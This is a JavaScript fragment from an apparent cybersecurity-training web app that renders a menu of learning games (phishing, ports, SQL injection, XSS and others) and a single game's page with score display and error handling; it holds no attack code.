  const IMPL = { phish: gamePhish, hats: gameHats, ports: gamePorts, firewall: gameFirewall, cipher: gameCipher, password: gamePassword, osi: gameOsi, sqli: gameSqli, xss: gameXss, mix: gameMix };

  CSA.renderGames = function (main) {
    const st = CSA.state();
    main.innerHTML = CSA.pageHead('gamepad-2', 'Play to learn', 'Games and labs', 'Short, replayable games that turn lessons into reflexes. Every game gives XP, and your best score is saved.') + `
      <div class="grid grid-3 stagger">${GAMES.map((g) => `<a class="game-card" href="#/game/${g.id}" style="--gc:${g.color}">${CSA.tile(g.icon, g.color, 'tile-lg')}<h3>${esc(g.name)}</h3><p>${esc(g.desc)}</p>${st.games[g.id] ? `<span class="best">${I('trophy')}Best ${st.games[g.id].best}% · played ${st.games[g.id].plays}×</span>` : '<span class="best" style="color:var(--muted)">Not played yet</span>'}</a>`).join('')}</div>`;
  };

  CSA.renderGame = function (main, id) {
    const g = GAMES.find((x) => x.id === id);
    if (!g) { main.innerHTML = '<div class="card">Game not found. <a href="#/games">Back to games</a></div>'; return; }
    const m = g.module && CSA.moduleById(g.module);
    main.innerHTML = `<div class="game-shell fade-in"><nav class="crumbs"><a href="#/games">Games</a>${I('chevron-right')}<span>${esc(g.name)}</span></nav>
      <div class="game-title">${CSA.tile(g.icon, g.color, 'tile-lg')}<h1>${esc(g.name)}</h1></div><div class="game-hud"><span class="chip accent" id="h1"></span><span class="chip" id="h2"></span><span class="spacer"></span>${m ? `<a class="btn-mini" href="#/m/${m.id}">${I('book-open')}Lesson: ${esc(m.title)}</a>` : ''}</div>
      <div class="game-stage" id="stage"></div></div>`;
    const stage = $('#stage', main);
    const hud = (a, b) => { const h1 = $('#h1', main); const h2 = $('#h2', main); if (h1) h1.innerHTML = a; if (h2) h2.innerHTML = b; };
    try { IMPL[id](stage, hud); } catch (e) { console.error(e); stage.innerHTML = `<div class="feedback bad">Oops, the game hit a problem: ${esc(e.message)}. <a href="#/games">Back to games</a></div>`; }
  };
})();
